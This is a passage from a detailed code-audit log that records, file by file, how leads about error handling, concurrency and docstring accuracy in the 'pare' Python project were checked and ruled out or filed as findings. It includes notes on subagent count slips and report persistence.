  `_ready.wait()` :121; p3:199 `self._session = session` (attach) is
  set-before-first-read on a single writer (docstring :189–194;
  `read()` :207 takes one synchronous reference snapshot) — rationale
  normalized at synthesis: the subagent's "no await between write and
  read" was loose, :121 does sit between, but the only other task
  (the owner) never touches `_session`. p4: :35/:37 imports (kind
  "unknown", zero per-call I/O); :134/:135 the intended network I/O
  (connect/initialize), guarded by :136 + same-task close; :142 the
  failure-path close is suppress-guarded so a cleanup failure cannot
  MASK the connect error about to be surfaced; :152 the teardown close
  — if `close()` itself hangs, `stop()`'s bounded wait + cancel is the
  documented abandonment valve; :197/:210/:224/:230 all flow through
  `_call`, which raises `McpConsoleSourceError` on every failure
  (:241–252) and propagates to the pane, which displays it (pane-side
  handling established dispatch 10 / A2 context — the device write is
  NOT best-effort); :244 `call_tool` is "safe from any task — only
  start/stop carry the task-affinity requirement" (module docstring
  :14–15; `_call`'s docstring :236–237). p5: 3/0/0 — all three
  docstring claims hold: row 1 (src :61) the `worker_prefix` default
  and "explicit, not hard-coded" rationale match `worker_prefix: str =
  ""` :80 and `_tool_name` :103–104; row 2 (src :108) "wait until it
  has connected (or failed)" holds on every handled path (connect
  failure, initialize failure, success all end with `_ready` set) —
  the one unhandled path (factory raise :132) is A3, not a false
  claim; row 3 (src :155) "BOUNDED" matches the explicit timeout :169.
  Row 1's evidence_line (77) is the known NOWHERE evidence row
  hand-checked genuine in step 1 (multi-line `def __init__(` signature
  folded onto one line); the ruling quotes actual source, not the
  evidence quote. Mechanical quote check: 41/41 hits, 0 mismatches (6
  offset WARNs, all matcher false-positives on repeated lines; script
  `/tmp/opencode/pare-audit/quote_check_mcp_console25.py`). Rejects
  characterized pre-dispatch (`/tmp/opencode/pare-audit/char_p5_fail25.py`):
  p1–p4 empty; p5 180 fragments = 19 objects = 3 exact dups + 16 gate
  failures, all genuine multi-line docstring/comment quotes (src
  :7/:14/:17/:20/:22/:42/:51/:70/:73/:110/:129/:138/:157/:159/:193/:236);
  no lost leads. Subagent RETURN "Ruled out: 30" = 13th recorded
  RETURN miscount (the report's Ruled-out section actually covers 40;
  confirmed 1 + ruled out 40 = 41 = the full lead count; p5 verdicts
  3/0/0 clean — no verdict miscount). Write denied (11th — 11 denied
  vs 4 non-denied); report persisted by synthesis after re-adjudication
  (ranged reads mcp_console.py:107–152, app.py:120–158 & :456–463,
  agent_core/workers/client.py:54–95, tests/test_tui_mcp_console.py)
  and spot-checks (8 ruled-out leads, own ranged reads — all hold, no
  flips; p3:199 rationale normalized). F1 category corrected [Q]→[A]
  at synthesis: a permanent, silent, non-self-healing hang of a
  long-lived async lifecycle task is A-class availability (the
  defensive-gap class of A1/A2), not a Q-class loud/self-limiting
  observability gap.
  **pare/tui/sources/mcp_console.py complete: 41/41 leads adjudicated;
  A3 its only finding (15th file fully adjudicated).**
- `pare/commands/worker.py` p2(1)+p5(39) (single task; 40 leads): 38 ruled
  out → W2, W3. p2: :194 the `except Exception: pass` in `_transport_of`
  is the documented best-effort (docstring :186–188 — "rendering must never
  fail because a status lookup did … over-warns rather than under-warns");
  the try does no I/O and the degradation (None → the remote wording)
  over-warns — the safe direction. p5: 37/39 — the mechanical split was
  34 consistent / 5 cannot_tell / 0 contradicted; synthesis resolved all
  five cannot_tells: rows 14/15/16/19 → consistent/TRUE by cross-file
  reads (agent.py:192 None sentinel + :244–246 the real WorkerManager
  bind; daemon.py:62–79 start_serving=False → await astartup() →
  serve_forever, corroborated by the daemon's own :55–61 comment;
  health.py:36–38 + _frida.py:31–32 the `mgr is not None` guards;
  manager.py:584–587 + :111 the failed-reload result omits tool_count →
  default 0); row 21 → W3 by cross-file chain trace + measurement.
  Highlights (all confirmed by synthesis spot-checks — full worker.py
  re-read + the ranged reads listed in the report): the
  reload-transaction claims (rows 1/4/18/31–34) match manager.py:570–597
  — one lock :582, `_unload_locked` first :583, the "unload half failed:"
  prefix :585; the destruction-body claims (rows 2–8) match :32–59
  (including the remote wording's survival claims and the unknown
  transport → remote fallback :58–59); the table claims (rows 11/12/20)
  match the eight row keys :157–166 (dispatch-15 established); the
  unload-semantics claims (rows 27–30) match manager.py:540–561,
  including the verbatim quoted "Order matters: everything before the
  disconnect is unconditional and cannot hang" comment :542–543 (worker.py
  calls it a docstring — a trivial citation imprecision, same function);
  the wording-precision claims (rows 35–39) match :241–263, including
  both "may still be running" branches :253–255, which agree with the
  manager's own disconnect-timeout text manager.py:555–557. Mechanical
  quote check: 40/40 hits, 0 mismatches, 0 offset WARNs (script
  `/tmp/opencode/pare-audit/quote_check_worker26.py`). Rejects
  characterized pre-dispatch (`/tmp/opencode/pare-audit/char_p5_fail26.py`):
  p1–p4 empty; p5 441 fragments = 49 objects = 39 exact dups + 10 gate
  failures (3 unique docstring/comment sentences, all adjacent to kept
  cite spans); no lost leads — and the rejected :213 sentence's claim
  (claiming "client disconnected" on a disconnect_timeout would contradict
  the warning printed right after it) resolves TRUE cross-file via
  manager.py:555–557. Subagent RETURN "Ruled out: 40" = 14th recorded
  RETURN miscount (actual: 1 confirmed + 39 ruled out = the full lead
  count; the RETURN also left p5:21 cannot_tell, so it reported only 1
  confirmed vs the final 2), and its ruled-out p5 list omitted p5:18
  (synthesis ruled it — manager.py:582–583, :545–546); the 13↔16 cannot_tell
  label swap normalized. Write DENIED (12th — 12 denied vs 4 non-denied);
  report persisted by synthesis after re-adjudication (all 40 leads, own
  ranged reads — no flips) and spot-checks.
  **pare/commands/worker.py complete: 40/40 leads adjudicated; W2 and W3
  its only findings (16th file fully adjudicated).**
- `pare/tui/widgets/transcript.py` (dispatch 27, single task, 36
  leads: p2(1)+p3(24)+p5(11)) — 36 ruled out, 0 findings (bullet ADDED
  THIS CLOSE — the dispatch-27 closeout dropped it): p2 1/1 — the :236
  `finally:` body is only `self._rewrapping = False` :237, it
  propagates rather than catches (the row's catches-field mislabel
  cosmetic); p3 24/24 — the file has zero async/await, all writes
  synchronous on Textual's single event loop, the 4 constructor writes
  :173–176 init-only; p5 11/11 — mechanical 9 consistent / 2
  cannot_tell / 0 contradicted, both cannot_tells resolved TRUE: :37
  reset() call sites in-file (:109/:127) + app.py:380/:833/:845, :136
  RichLog renders each write once and _render_line only crops/extends
  stored strips (textual _rich_log.py:252–262, :309–320); quote check
  36/36 hits, 0 mismatches, 4 offset WARNs (all benign — matcher hit
  earlier duplicate lines); rejects p2 9 fragments = 1 exact dup, p5
  126 fragments = 11 exact dups + 3 gate failures (docstring sentences
  adjacent to kept leads — no lost leads; the rejected :151 "every
  entry renders to at least one line" resolves TRUE via
  _rich_log.py:255–257 blank-line append). RETURN "Ruled out: 26
  leads" + "consistent=7" (actual 36 = 1+24+11; consistent=9) = 15th
  recorded RETURN miscount; report persisted by synthesis after
  re-adjudication + spot-checks (13th denied write).
  **pare/tui/widgets/transcript.py complete: 36/36 leads adjudicated;
  zero findings (17th file fully adjudicated).**
- `pare/heartbeat.py` (dispatch 28, single task, 31 leads:
  p2(2)+p3(5)+p4(2)+p5(22)) → W4 filed (Low — the W4 row above), 30
  ruled out: p2 2/2 — the :59 "never raises" property is true (the
  in-file try :73–85 catches everything; the handler records
  last_error, resets _ensured, returns False) but the :60–62 rationale
  is stale at HEAD → W4; the p2-A:2 row's `catches: "finally"` is a
  cosmetic mislabel (heartbeat.py has no finally clause; :86 is the
  post-try success path); p3 5/5 — the file has zero async/await,
  every write a synchronous single-assignment inside beat() (no
  read-modify-write), beats serialized one per `_sweep_loop` iteration
  (agent.py:287–296); cross-path note checked, benign: last_error /
  last_beat_at ARE read by /health via getattr (health.py:106/:114 in
  `_heartbeat_line` :102–117, verified the only reader of heartbeat
  state — the other last_error hits in worker.py/base.py/statusbar.py
  are unrelated classes), but the writes are atomic single
  assignments, so no torn-read or lost-update hazard; p4 2/2 — one
  guarded network region (ensure_workbench :75 + upsert :77–79, both
  inside the :73–85 try; failure handled per design — last_error
  recorded, _ensured reset, returns False), kind mislabels #9–#10
  (p4:1 `fs_query`→HTTP, p4:2 `file_write`→local serialization); p5
  21/22 — raw 14 consistent / 8 cannot_tell / 0 contradicted; of the 8
  cannot_tells: 3 resolved consistent cross-file (p5:2/p5:3/p5:20 via
  agent.py:305–315 — the beat runs only after a successful sweep,
  invoked via asyncio.to_thread), 1 flipped to W4 (p5:21 — the
  subagent resolved it "consistent" citing agent.py:316–319, the very
  catches that falsify the rationale; synthesis re-adjudicated
  CONTRADICTED; first synthesis-side flip into a finding), 4 remain
  genuinely cannot_tell (p5:6 put_object_content and p5:8 read_audit —
  ArcticBase SERVER-side, spec :430–432 §8.2, ArcticBase not in repo or
  venv; p5:9 the 206 B/row premise — spec §9 :477 "measured
  2026-09-08", the arithmetic internally consistent; p5:16 the
  staleness reader is the Pi status page, 100.97.133.126 — not
  host-checkable). Quote check 31/31 hits, 0 mismatches, 1 offset WARN
  (p3:3 claimed :84 `self._ensured = False`; the matcher hit the
  identical line at :54 first — benign). Rejects 2 rows = both
  quote_mismatch, 0 dups, 0 unparsed, both off-by-one caller-side rows
  (the claimed text is in this file's OWN module docstring at :25/:26,
  cited at :24/:25); both claims TRUE (the to_thread wrap at
  agent.py:313–315; the blocking urllib client per arcticbase.py:94);
  the families are covered by kept rows p5:12/p5:2/p5:20 — no lost
  leads; rejects characterized by synthesis (the subagent had the
  rejects file "not accessible"). RETURN "Ruled out: 31 leads" counts
  p5:21; "p5 verdicts seen: consistent=18 contradicted=0
  cannot_tell=4" = the subagent's ADJUDICATED tallies, not raw (raw
  14/8/0 — the 4 non-consistencies = 3 cross-file resolutions + 1 →
  W4, not a miscount). 14th subagent write denial; report persisted by
  synthesis after re-adjudication + spot-checks.
  **pare/heartbeat.py complete: 31/31 leads adjudicated; W4 its only
  finding (18th file fully adjudicated).**
- `pare/repeat_guard.py` (dispatch 29, single task, 31 leads:
  p2(1)+p3(8)+p5(22)) → no findings, 31 ruled out: p2 1/1 — the :37
  `except (TypeError, ValueError)` in _signature (:35–38) is a
  deliberate fallback, not a swallow: json.dumps(..., default=str)
  :36 serializes the common non-JSON-native cases; repr(arguments)
  :38 is the last resort and always yields a stable str key; no error
  becomes a misleading success. p3 8/8 — the file has zero async/await
  (verified by count); the guard is constructed fresh per turn
  (agent.py:602) and every method is a straight-line synchronous
  read-modify-write with no await between read and write, so no write
  can interleave on the single-threaded event loop; the :67–68
  __init__ assignments are constructor-local with no cross-path
  consumer. p5 22/22 — raw 20 consistent / 2 cannot_tell / 0
  contradicted; all 20 consistent verified TRUE by synthesis (full
  re-read, all 135 lines); both cannot_tells resolved consistent
  cross-file — p5:107 (the tripped() docstring "used to escalate a
  confirmed spin to the operator"): the escalation chain is the
  established trigger-1 call site, agent.py:809–816 (guard.tripped →
  guard.entry → spin_question → _settle_and_handback → return; the
  trigger-1 comment at agent.py:644–646); p5:121 (the entry()
  docstring): entry()'s sole external consumer is agent.py:811 — the
  operator-handback question builder, exactly the documented purpose —
  and a repo-wide grep finds zero `_seen`/`_Entry` access outside
  repeat_guard.py (pare/, tests/, bench/, scripts/; the test subclass
  tests/test_publish_artifact_descriptor.py:466 also respects the
  public API); the "should" is prescriptive for future callers and the
  verifiable kernel (read-only accessor :122–123, sole external
  consumer uses it, no in-repo private access) is TRUE. Quote check
  31/31 hits, 0 mismatches, 0 offset WARNs (scratch
  /tmp/opencode/pare-audit/quote_check_repeat_guard29.py,
  whitespace-normalized exact-line or up-to-7-line span containment).
  Rejects: all 5 rejects files for this file are 0 bytes — nothing to
  characterize. RETURN "Ruled out: 31 leads" exact; "p5 verdicts seen:
  consistent=19 contradicted=0 cannot_tell=2" = 16th recorded RETURN
  miscount (raw measured 20/0/2; the report's own consistent-row list
  carries 20 rows — a plain count slip, no lead changed class;
  contrast dispatch 28, where the ADJUDICATED tallies were explicitly
  not a miscount). 15th subagent write denial; report re-sent verbatim
  on session resume and persisted by synthesis after re-adjudication +
  spot-checks.
  **pare/repeat_guard.py complete: 31/31 leads adjudicated; zero
  findings (19th file fully adjudicated).**
- `pare/commands/mitm.py` (dispatch 30, single task, 30 leads:
  p2(9)+p4(4)+p5(17); p1 and p3 are `{"none": true}`) → no
  findings, 29 ruled out + 1 cannot_tell: p2 9/9 — p2-A:32
  the FileNotFoundError arm re-raises as DaemonNotFound
  (_NOT_FOUND :12–14 — the install hint — delivered by the
  :64 handler): deliberate conversion, not a swallow;
  p2-A:64 the (DaemonNotFound, FileNotFoundError) handler —
  the FileNotFoundError arm is UNREACHABLE (the only spawn is
  _launch_daemon :28–33, which converts FNE→DaemonNotFound at
  :32–33; communicate() :34 does not spawn) — defensive
  redundancy, both arms yield the same correct message, no
  trigger/consequence/skipped step (the subagent's proposed
  F2 [Q] re-adjudicated OUT — not the Q1/Q2 gap class and not
  the speculative-future-drift class this audit declines to
  file); p2-A:83 the JSONDecodeError/ValueError arm yields
  the actionable "is the daemon running? (/mitm up)" hint;
  p2-B:29/:63 inside their enclosing tries; p2-B:34/:77
  genuinely un-try'd (subagent HOLDS) but framework-
  propagating — the standard unguarded command exception
  path (agent_core/commands/registry.py:49,
  pare/agent.py:557–564) logs without a false success, and
  there is NO in-file cleanup step to skip (the daemon's
  lifetime is operator-managed via /mitm down — the :51
  description); :77 additionally guarded upstream by the
  :73–76 unavailable() check and downstream by the :78–80
  isError / :81–87 JSON handlers (refusals in call_tool
  return error-shaped results, risk_pool.py:518–523);
  p2-B:82 not an await at all — a synchronous json.loads
  inside the :81–87 try (p2 part-B synchronous-call
  mislabel, instance #1); p2-C:29 proc kept (assigned) and
  used at :34–35. p4 4/4 — :29 the spawn fully handled (FNE
  → DaemonNotFound → the :64–66 message; rc surfaced at :67;
  full output relayed :68); :72/:73 no external effect (a
  lazy in-repo import, a local advisory-guard call — kind
  "unknown" under-labels, instances #11–#12); :77 the
  guarded MCP tool call (unavailable check :73–76, isError
  :78–80, JSON :81–87; risk gating + operator approvals run
  inside call_tool, risk_pool.py:502–523; the worker's
  command path is the W3-covered workers.yaml:97 entry —
  instance #13). p5 17/17 closed — raw 16 consistent (rows
  1–4, 6–17) / 1 cannot_tell (row 5) / 0 contradicted; all
  16 consistent verified TRUE by synthesis (full re-read,
  all 88 lines; every evidence quote re-checked); the single
  cannot_tell (p5:24 — "`up` prints the mitmweb UI URL on
  its own line", docstring :22–27) is NOT resolvable in-repo:
  the pare-mitm-daemon binary is external (_NOT_FOUND :12–14
  points at `pip install -e ~/Projects/pare-mitm-mcp`) and
  tests/test_mitm_commands.py:51–61 mocks _launch_daemon,
  asserting only "daemon up" — closed, not a finding. Quote
  check 30/30 hits, 0 mismatches, 0 offset WARNs (scratch
  /tmp/opencode/pare-audit/quote_check_mitm30.py,
  whitespace-normalized exact-line or up-to-7-line span
  containment). Rejects: the p5 rejects file is 153 not_json
  field-per-line fragments → 17 objects, all EXACT
  duplicates of kept leads (0 gate failures, 0 appended —
  canonical recover_fragments.py run, idempotent); p1–p4
  rejects 0 bytes. FIRST recorded stale-brief-source-
  description deviation: the brief's "Source under audit"
  paragraph described the pre-base function-based version
  (module functions up()/down()/status()/unavailable()/
  mitm(args), subprocess.Popen, proc.communicate(timeout=2/
  5), `except OSError: return`, `except ImportError: return
  "pare-mitm daemon not installed — pip install pare[mitm]"`)
  that does not exist at HEAD; the actual file is the class-
  based `Mitm(Command)` with _launch_daemon (:21–35) /
  _result_text (:38–42) and asyncio.create_subprocess_exec —
  the version since eb9a860/e9edf9f/1ed65c7, all pre-audit-
  base 050751e (tree code-identical); no lead was affected
  (the 30 leads' own quotes were canonical — 30/30 at the
  dispatch-time quote check — and the subagent, per the
  brief's ground rule, read the file in full, flagged the
  mismatch in its RETURN (its F1 [W][Low]), and adjudicated
  against the file, not the description). The subagent's
  five proposed findings re-adjudicated by synthesis: F1
  [W][Low] = the dispatch artifact (no code finding —
  recorded in notes.md, no findings-table entry); F2 [Q][Low]
  = the p2-A:64 unreachable arm (ruled out above); F3
  [Q][Low] = the p5:24 cannot_tell (not a finding); F4/F5
  [Q][Low] = inventory label artifacts (p4 kind "unknown"
  instances #11–#13; p2 part-B synchronous-call mislabel
  instance #1 — recorded in Inventory quality). RETURN
  "Ruled out: 18 leads" (actual 30 closed) = 17th recorded
  RETURN miscount (plain count slip — the report's own per-
  lead rulings cover all 30 — 13 p2/p4 + 17 p5 — no lead
  changed class); "p5 verdicts seen: consistent=16
  contradicted=0 cannot_tell=1" exact against raw. 16th
  subagent write denial; report returned in full in the
  RETURN and persisted by synthesis after re-adjudication +
  full re-read. **pare/commands/mitm.py complete: 30/30 leads
  adjudicated (29 ruled out + 1 cannot_tell); zero findings
  (20th file fully adjudicated).**
- `pare/tui/session.py` (dispatch 31, single task, 30 leads:
  p2(5)+p3(4)+p4(5)+p5(16); p1 is `{"none": true}`) → no
  findings, 30 ruled out (26 direct + 4 p5 cannot_tells
  resolved consistent cross-file via agent_core/client.py):
  p2 5/5 — p2-A:129 the CancelledError re-raise keeps the
  deliberate-stop path (stop()'s :86 cancel) off :133/:135
  (the :120–121 "deliberate shutdown, not a connection loss"
  contract); p2-A:131 the read-error arm — logged :132,
  DaemonDisconnected("error") :133, return :134 — the
  :33–36 documented design; p2-A:144 the required
  subscriber isolation (the :138–140 "must not wedge the
  reader loop" contract) — logs and continues; p2-B:76 NOT
  an await — an asyncio.create_task site (p2 part-B
  create_task mislabel, instance #2 — instance #1
  pare/agent.py:266); p2-C:76 the task kept (assigned to
  _reader_task) and cancelled+awaited in stop() :84–88.
  p3 4/4 — :59 zero-I/O ctor plain store (DaemonConnection
  ctor zero-I/O too, client.py:31–35); :76 unconditional
  store — the :69 guard read feeds the :70 raise, not the
  write, and the assignment is one synchronous statement —
  no lost-update window despite the :75 await; :84 atomic
  tuple swap (one synchronous expression) — the idempotency
  pattern; :115 synchronous GIL-atomic append and the
  reader iterates a list() copy (_dispatch :141). p4 5/5 —
  :58 no external effect (ctor zero-I/O — the socket opens
  in connect(), client.py:39–41); :75 propagates, no in-
  file cleanup step; :89 guarded downstream (close()
  idempotent, client.py:71–80); :110 propagates, send side
  stateless (client.py:51–55 write-only); :127 guarded
  HERE :126–134 (failure_handled_here: yes — CancelledError
  re-raised :129–130, Exception → log+dispatch :131–134,
  EOF → :135). All five p4 rows carry the inventory's kind
  "db"/target "computed" over-label (instances #14–#18).
  p5 16/16 closed — raw 12 consistent (rows 4–13, 15, 16) /
  4 cannot_tell (rows 1/2/3/14 — lines 4/6/8/105) / 0
  contradicted; the 4 cannot_tells are the module
  docstring's DaemonConnection claims, resolved consistent
  against the installed agent_core/client.py (receive's
  "Does NOT hold _read_lock" docstring :60–62 + lock-free
  loop :65–69; the chat/command/command_stream helpers'
  `async with self._read_lock` :93/:116/:139 with readlines
  :99/:124/:147; send write-only :51–55); the 12
  consistent verified TRUE by synthesis (full re-read, all
  147 lines; every evidence quote re-checked; the "only
  thing in pare.tui" claim by repo-wide grep — session.py
  the sole code owner, app.py:438/:815 comments only).
  Quote check 30/30 hits, 0 mismatches, 3 benign span NOTEs
  (p5:8/36/123 — up-to-7-line span containment, exact after
  normalization; scratch
  /tmp/opencode/pare-audit/quote_check_session31.py,
  whitespace-normalized exact-line or up-to-7-line span
  containment). Rejects: the p5 rejects file is 198
  not_json field-per-line fragments → 22 objects = 16 EXACT
  duplicates of kept leads + 6 gate failures (the line-
  split docstring artifact class, dispatches 14/16 — fails
  at lines 4/49/50/113/121/139; every one re-checked
  consistent: family (a) raising-subscriber lines 49/50
  (class docstring :50–51) + 139 (_dispatch docstring
  :138–140) — the inner try/except :142–147 catches-logs-
  continues so a raising subscriber never reaches :131–134;
  family (b) sync fan-out line 113 (subscribe docstring
  :113–114, class :48–51) — no await between :127 decode
  and :128 dispatch + single-threaded event loop + list()
  copy :141 → synchronous in-order fan-out; line 4 = p5:4
  family, line 121 = p5:36 family — no lost leads, no new
  leads); p1–p4 rejects 0 bytes. The RETURN's single
  "Confirmed: [W][Low] p5:4/6/8/105" is the cannot_tell-
  resolution block mislabeled as a finding — the docstring
  is ACCURATE (the W1–W4 class requires an in-repo comment
  falsified by a direct read) — reclassified non-finding,
  no findings-table entry. RETURN "Ruled out: 29 leads"
  (actual 30 closed) = 18th recorded RETURN miscount (plain
  count slip — the report's Ruled-out section holds 26
  bullets + the F1 block's 4 resolutions = all 30 — no lead
  changed class); "p5 verdicts seen: consistent=16
  contradicted=0 cannot_tell=0" = the subagent's
  ADJUDICATED tally (raw 12/4/0 — disclosed, not a
  miscount — dispatch-28 precedent). 17th subagent write
  denial; report returned in full in the RETURN and
  persisted by synthesis after re-adjudication + full
  re-read.
  **pare/tui/session.py complete: 30/30 leads adjudicated;
  zero findings (21st file fully adjudicated).**
 - `pare/tools/read_vault_doc.py` (dispatch 32, single
   task, 26 leads: p2(2)+p4(1)+p5(23); p1 and p3 are
   `{"none": true}`) → no findings, all 26 ruled out:
   p2 2/2 — p2-A:47 the FileNotFoundError arm returns a
   JSON error string :48–49 (no log/re-raise); p2-A:50
   the broad Exception arm returns type+message :51–52 —
   both correct per the Tool base-class contract (agent_
   core/tools/base.py:28-30: "errors that should reach
   the LLM are returned as descriptive strings, not
   raised"; the executor's catch-all, executor.py:130-
   131, is a safety net, not the primary mechanism);
   p4 1/1 — :46 `await ctx.agent.retrieval.get_document(
   doc_id)` is the file's only external effect: kind
   "http" GENUINE (RetrievalClient.get_document is an
   httpx GET, agent_core/retrieval.py:66-67; timeout
   30.0 at :30; ValueError :64-65; 404→FileNotFoundError
   :69-70), guarded HERE :45–52 (failure_handled_here:
   yes); `target: "computed"` over-labeled — the
   "computed" value is the doc_id at :41, the effect is
   the retrieval-service call, instance #19 of the p4
   over-label family; p5 23/23 closed — raw 23
   consistent / 0 contradicted / 0 cannot_tell, every
   one verified TRUE (full re-read, all 61 lines; every
   evidence quote re-checked). Quote check 26/26 hits,
   0 mismatches, 1 benign span NOTE (p5:30 — quote fully
   contained on line 30, missing the line's leading
   `"`; exact after normalization; scratch
   /tmp/opencode/pare-audit/quote_check_read_vault_doc32.
   py). Rejects: the p5 rejects file is 1881 bytes / 6
   well-formed quote_mismatch objects — a NEW sub-flavor
   vs the not_json fragment class: wrap spans (line 6
   spans the :5→:6 module-docstring wrap; five line-23
   rows span the :22→:23 `description` string wrap) —
   every quote a true substring once the adjacent string
   literals are dequoted/joined (verified mechanically);
   all verdict "consistent"; not a verification gap, no
   lost leads, no new leads; p1–p4 rejects 0 bytes.
   Slot re-check: 13th recorded slot deviation — via
   direct llama-server queries (egpu :8084, main :8081)
   instead of the manager /v1/models (:11434): the
   manager token file /etc/llama/manager-token.env is
   640 root:_llama-mgr, unreadable as `edible` (its not-
   world-readable state itself satisfies the S drift
   check); Qwen3.6-35B-A3B-UD-IQ4_NL_XL loaded on the
   egpu (P40, GPU1 UUID = SLOT_EGPU_DEVICE, matches),
   Qwen3.8-27B-UD-Q6_K on main, gemma-4-26b-a4b-it-
   q4_k_m unloaded; reviewer-egpu pinned to the loaded
   Qwen3.6 — no impact; proceeded per the dispatch-19
   precedent. 18th subagent write denial (18 denied vs
   4 non-denied) — report returned in full in the RETURN
   and persisted by synthesis after re-adjudication +
   full re-read. RETURN "Ruled out: 26 leads" EXACT (no
   RETURN miscount this dispatch — contrast dispatch
   31's 18th recorded miscount); "p5 verdict tallies:
   consistent=23 contradicted=0 cannot_tell=0" EXACT
   against raw (no p5 miscount). **pare/tools/
   read_vault_doc.py complete: 26/26 leads adjudicated;
   zero findings (22nd file fully adjudicated).**
 - `scripts/check_arcticbase_md_escaping.py` (dispatch
   33, single task, 24 leads: p2(2)+p3(5)+p5(17); p1
   and p4 are `{"none": true}`; +1 recovered p3 rejects
   fragment = 25 leads adjudicated) → no findings, all
   25 ruled out: p2 2/2 — p2-A:38 and p2-A:53 both catch
   ImportError (not bare/broad Exception) and sys.exit
   with a descriptive message — correct fail-loud
   behavior for a check script, the opposite of error
   swallowing; p3 6/6 — the file is purely sync
   single-threaded (no asyncio, no threading, no
   multiprocessing, no file I/O, no network, no awaits):
   the :72 constructor assignment, the :76/:79/:83
   handle_starttag appends, and the :118/:125 main-local
   `leaks` writes are ruled out by definition (p3:79 =
   the recovered line-79 rejects fragment, quote
   verified against source line 79, cited "p3:79
   (recovered)"); p5 17/17 — raw tallies over kept
   jsonl consistent=9/contradicted=0/cannot_tell=8
   (EXACT), all 9 consistent verified TRUE (synthesis
   full re-read, all 147 lines, every in-file cite);
   all 8 cannot_tells resolved consistent cross-file by
   the subagent against the sibling ArcticBase checkout
   (HEAD bbf9a7e — FIRST dispatch granted it; READ-ONLY,
   ranged reads only; ArcticBase is consumed, not
   modified), verified by synthesis: p5:5/:6/:11 via
   render.py:21-33 `_make_md` (the tasklists fallback
   `except Exception: pass` at :30-32 — ImportError ⊂
   Exception, so the script docstring's "swallows the
   ImportError" is accurate; the :21-33 structure is an
   exact mirror of PARE's build_renderer :42-60),
   p5:9/:10 via backend/pyproject.toml:13
   `mdit-py-plugins>=0.4` + render.py:27-29, p5:15/:16
   via MdViewer.svelte:32 (the iframe has no `sandbox`
   attribute), p5:7 the forward-looking drift statement
   true by construction. Quote check 24/24 hits, 0
   mismatches, 2 benign span NOTEs (p5:12/p5:13 — quote
   omits one `"` of the `"""` triple-quote delimiter on
   line 68; fully contained on line 68; scratch
   /tmp/opencode/pare-audit/quote_check_arcticbase33.
   py). Known off_by_one: p5 lead 2 evidence_line 146 —
   evidence_quote "raise SystemExit(main())" sits on
   line 147 (line 146 is `if __name__`). Rejects: the
   p5 rejects file (153 not_json field-per-line
   fragments) reassembles 1:1 full-tuple-identical with
   the 17 kept leads — a degenerate-format run
   recovered 2026-11-15 (this pass is one of the 29
   zero-byte p5 passes); no gap, no lost leads, no new
   leads. The p3 rejects file (1 fragment, cap-
   truncated, all fields recoverable) = the audit's
   only true lost lead — the line-79 handle_starttag
   append — recovered into the brief as the 25th lead;
   p1/p2/p4 rejects 0 bytes. Slot re-check: 14th
   recorded slot deviation — via direct llama-server
   queries (egpu :8084, main :8081) instead of the
   manager /v1/models (:11434): the manager token file
   /etc/llama/manager-token.env is 640 root:_llama-mgr,
   unreadable as `edible` (its not-world-readable state
   itself satisfies the S drift check); Qwen3.6-
   35B-A3B-UD-IQ4_NL_XL loaded on the egpu, Qwen3.8-
   27B-UD-Q6_K on main, gemma-4-26b-a4b-it-q4_k_m
   unloaded; reviewer-egpu pinned to the loaded
   Qwen3.6 — no impact; proceeded per the dispatch-19
   precedent. 19th subagent write denial (19 denied vs
   4 non-denied) — report returned in full in the RETURN
   and persisted by synthesis after re-adjudication +
   full re-read + the ArcticBase ranged reads. RETURN
   "Ruled out: 25 leads" EXACT (no RETURN miscount this
   dispatch — contrast dispatch 31's 18th recorded
   miscount); the RETURN's p5 raw tallies
   (consistent=9 contradicted=0 cannot_tell=8) EXACT
   against the kept jsonl (no p5 miscount). **scripts/
   check_arcticbase_md_escaping.py complete: 24 kept
   leads + the recovered line-79 fragment all
   adjudicated (25 total); zero findings (23rd file
   fully adjudicated).**
 - `pare/tui/prefs.py` (dispatch 34, single task, 22
   leads: p2(8)+p3(1)+p4(9)+p5(4); p1 is `{"none":
   true}` (15 bytes), verified pre-dispatch) → no
   findings, all 22 ruled out: p2 8/8 — p2-A:35
   FileNotFoundError silently returns None (missing
   file is documented design for a preferences
   config); p2-A:37 OSError/UnicodeDecodeError caught
   with logger.warning then None (documented
   "unreadable" fallback); p2-A:42
   json.JSONDecodeError caught with logger.warning
   then None (documented "corrupt" fallback);
   p2-A:81 BaseException in save_theme's inner block
   cleans up the temp file then re-raises (no error
   hiding); p2-A:84 the OSError swallow on
   os.unlink(tmp) is minor cleanup only (the outer
   BaseException re-raises, so the save failure still
   propagates); p2-A:87 OSError caught with
   logger.warning and return False (matches the
   docstring "Returns False, with a warning, on any
   failure."); p2-B:1 and p2-C:1 are mislabeled
   leads — both quote the line-1 module docstring, and
   the file contains no async code at all (grep for
   await/async def/create_task/asyncio = 0); p3 1/1 —
   p3:72 `data["theme"] = theme` operates on a local
   dict (`data = _read(path) or {}`); no concurrent
   readers, no awaits, purely synchronous save; p4
   9/9 — p4:25 `kind: "env_read"` over-label (`env` is
   a Mapping[str, str] parameter, not os.environ;
   local dict lookup — instance #20 of the p4 over-
   label family, #19 was dispatch 32's read_vault_doc
   p4:46); p4:34 read_text guarded by try/except
   :33–:39 (failure returns None with warning);
   p4:74 mkdir inside outer try/except OSError
   :73–:89 (failure returns False with warning);
   p4:75 mkstemp inside the outer try/except OSError;
   p4:77 os.fdopen inside both the outer OSError and
   inner BaseException handlers; p4:78 json.dump,
   p4:79 fh.write, p4:80 os.replace all inside the
   inner BaseException handler (failure triggers
   cleanup and re-raise); p4:83 os.unlink is the
   cleanup handler itself (its own OSError swallowed —
   minor cleanup only); p5 4/4 — raw tallies over kept
   jsonl consistent=4/contradicted=0/cannot_tell=0
   (EXACT), all 4 verified TRUE (synthesis full
   re-read, all 90 lines, every in-file cite): p5:3
   load_theme extracts only "theme" while save_theme
   preserves other keys; p5:32 _read warns at :38 and
   :43 for unreadable/corrupt; p5:68 :71 reads
   existing data, :72 sets only "theme", the full
   dict is written; p5:70 consistent in substance
   (every reachable failure path returns False with a
   warning; the inner `except BaseException` re-raises
   non-OSError, but `data` is {} or json.loads output
   so it is always JSON-serializable — the only escape
   is unreachable; not a W finding: the in-repo
   comment is not falsified by a direct read). Quote
   check 22/22 hits, 0 mismatches, 0 NOTEs (+ 4/4 p5
   evidence hits; scratch /tmp/opencode/pare-audit/
   quote_check_prefs34.py). Rejects: the p4 rejects
   file (4798 bytes / 81 not_json field-per-line
   fragments) reassembles 1:1 stream-order-identical
   (except the gate-stamped `file` field) with the 9
   kept leads — a degenerate-format run recovered
   2026-11-15; no gap, no lost leads, no new leads.
